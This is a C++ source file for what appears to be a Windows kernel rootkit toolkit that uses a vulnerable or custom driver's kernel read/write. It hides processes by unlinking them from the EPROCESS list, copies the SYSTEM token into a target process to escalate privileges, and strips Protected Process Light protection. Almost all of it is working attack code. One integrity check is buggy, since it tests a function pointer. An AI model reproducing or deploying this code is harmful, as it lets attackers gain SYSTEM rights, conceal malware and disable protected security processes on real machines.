#include "Kit.h"

//thx for reading my code ;)

UINT64 Kit::admineprocess() {
    //code to get sedebug priv in current process
    HANDLE hToken;
    LUID luid;
    TOKEN_PRIVILEGES tp;

    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &hToken);
    LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &luid);

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(hToken);

    //getting ntobase
    UINT64 ntobase = 0;
    LPVOID drivers[1024];
    DWORD filler;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &filler)) {
        ntobase = reinterpret_cast<uint64_t>(drivers[0]);
    }
    else {
        printf("need to run as admin.\n");
    }
    UINT64 ps_system_pointer = ntobase + offsets.PsInitialSystemProcess;
    UINT64 result;

    driver.Read(&result, ps_system_pointer, 0x8);
    printf("Found EPROCESS struct using sedbg at %llx\n\n", result);
    return result;
}


UINT64 Kit::getprocessbypid(UINT64 pid)
{
    UINT64 listEntry = driver.GetEPROCESS();

    if (listEntry == 0) {
        printf("Need to run as admin, you do not provide an EPROCESS struct. Finding struct now.\n");
        listEntry = admineprocess();
    }

    UINT64 firstEntry = listEntry;

    //printf("Eprocess list: %llx, uniqueprocid: %llx,  activelinks: %llx\n", listEntry, offsets.EP_UniqueProcessId, offsets.EP_ActiveProcessLinks);
   
    while (true)
    {
        UINT64 currentpid;
        driver.Read(&currentpid, listEntry + offsets.EP_UniqueProcessId, 0x8);
        if (currentpid == pid) {
            return listEntry;
        }
        driver.Read(&listEntry, listEntry + offsets.EP_ActiveProcessLinks, 0x8);

        listEntry -= offsets.EP_ActiveProcessLinks;

        if (listEntry == firstEntry)
            break;
    }
    return NULL;
}



void Kit::hideprocessbypid(UINT64 pid) {

    // patching linked list.
    UINT64 entrytomodify = getprocessbypid(pid);
    UINT64 forward;
    driver.Read(&forward, entrytomodify + offsets.EP_ActiveProcessLinks, 0x8);

    UINT64 backward;
    driver.Read(&backward, entrytomodify + offsets.EP_ActiveProcessLinks + 0x8, 0x8);
    // go forward -> then patch the backward to = the backward

    // go backwards -> patch the forwards  to the forwards 

    // walk the forwards and patch
    // forward patch should be the same
    driver.Write(forward + 0x8, backward);
    driver.Write(backward, forward);
    printf("hid process\n");
}




void Kit::tokenupgrader(UINT64 pid) {
    UINT64 processtoupgrade = getprocessbypid(pid);

    UINT64 systemeprocess = getprocessbypid(4);

    UINT64 systemtoken;
    driver.Read(&systemtoken, systemeprocess + offsets.EP_Token, 0x8);

    driver.Write(processtoupgrade + offsets.EP_Token, systemtoken);
    printf("Upgraded token!\n");
    //this should work
}

void Kit::tokenupgradebyaddr(UINT64 addr) {
    UINT64 systemeprocess = getprocessbypid(4);
    UINT64 systemtoken;
    driver.Read(&systemtoken, systemeprocess + offsets.EP_Token, 0x8);
    driver.Write(addr + offsets.EP_Token, systemtoken);
    printf("Upgraded token!\n");
}

void Kit::unhidebyaddr(UINT64 addr) { //puts the address after system bc thats stable i guess
    UINT64 systemeprocess = getprocessbypid(4);
    UINT64 sysflink;
    driver.Read(&sysflink, systemeprocess + offsets.EP_ActiveProcessLinks, 0x8);
    //patching your own program by changing the blink -> the flink of system
    driver.Write(addr + offsets.EP_ActiveProcessLinks + 0x8, systemeprocess + offsets.EP_ActiveProcessLinks); //was 1d8
    //now patch your flink -> the old flink
    driver.Write(addr + offsets.EP_ActiveProcessLinks, sysflink);
    //patch the old flink's blink to your own flink. 
    driver.Write(sysflink + 0x8, addr + offsets.EP_ActiveProcessLinks);
    //patching the system process, changes flink -> my own flink
    driver.Write(systemeprocess + offsets.EP_ActiveProcessLinks, addr + offsets.EP_ActiveProcessLinks);
    printf("succeeded!\n");
}

bool HighInteg() { //really short check to see if i have high integrity or not
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, 4); // Try to peek at PID 4 (System)
    if (h) { CloseHandle(h); return true; }
    return false;
}

UINT64 Kit::getkrnlbase(const char* targetName) {
    if (!HighInteg) {
        printf("You do not have high integrity, upgrading current session. \n");
        DWORD myPid = GetCurrentProcessId();
        tokenupgrader(myPid);
    }
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded)) {
        for (int i = 0; i < (cbNeeded / sizeof(drivers[0])); i++) {
            char szDriver[256];
            if (GetDeviceDriverBaseNameA(drivers[i], szDriver, sizeof(szDriver)) && _stricmp(szDriver, targetName) == 0) {
                return (UINT64)drivers[i];
            }
        }
    }
    return 0;
}


void Kit::removeppl(UINT64 pid) {
    UINT64 target = getprocessbypid(pid);
    

    UINT64 siglvl;
    driver.Read(&siglvl, target + offsets.EP_SignatureLevel, 0x8);

    printf("overwriting signature level, section signature, and ps_protection here: %016llx\n", siglvl);

    siglvl &= ~0xFFFFFFULL;
    printf("signature new val: %016llx\n", siglvl);

    driver.Write(target + offsets.EP_SignatureLevel, siglvl);
    printf("done\n");

}
